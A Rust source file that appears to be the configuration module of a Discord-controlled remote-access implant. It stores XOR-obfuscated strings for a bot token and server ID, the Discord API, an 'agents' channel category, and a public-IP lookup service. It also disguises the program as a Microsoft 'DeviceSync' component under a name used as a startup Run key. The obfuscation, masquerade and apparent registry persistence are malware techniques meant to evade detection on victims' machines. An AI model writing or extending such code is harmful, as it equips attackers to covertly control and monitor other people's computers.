// Build-time obfuscated constants. Edit the plaintext, keep the XOR key.
const K: u8 = 0x5B;

const fn dec<const N: usize>(mut a: [u8; N]) -> [u8; N] {
    let mut i = 0;
    while i < N {
        a[i] ^= K;
        i += 1;
    }
    a
}

fn s(v: &[u8]) -> String {
    // constants are stored XOR-encoded; XOR is symmetric
    let mut b = v.to_vec();
    for x in &mut b {
        *x ^= K;
    }
    String::from_utf8_lossy(&b).into_owned()
}

// ---- edit these ----
pub static TOKEN: &[u8] = &dec(*b"--token--");
pub static GUILD: &[u8] = &dec(*b"--guild_id--");
// --------------------

pub static HOST: &[u8] = &dec(*b"discord.com");
pub static API: &[u8] = &dec(*b"/api/v10");
pub static UA: &[u8] = &dec(*b"DiscordBot (https://discord.com, 1.0)");
pub static IP_HOST: &[u8] = &dec(*b"ipv4.myip.wtf");
pub static CATEGORY: &[u8] = &dec(*b"agents");

pub static VENDOR: &[u8] = &dec(*b"Microsoft");
pub static APP: &[u8] = &dec(*b"DeviceSync");
pub static RUNKEY: &[u8] = &dec(*b"DeviceSync");

pub fn token() -> String {
    s(TOKEN)
}
pub fn guild() -> String {
    s(GUILD)
}
pub fn host() -> String {
    s(HOST)
}
pub fn api() -> String {
    s(API)
}
pub fn ua() -> String {
    s(UA)
}
pub fn ip_host() -> String {
    s(IP_HOST)
}
pub fn category() -> String {
    s(CATEGORY)
}
pub fn vendor() -> String {
    s(VENDOR)
}
pub fn app() -> String {
    s(APP)
}
pub fn runkey() -> String {
    s(RUNKEY)
}
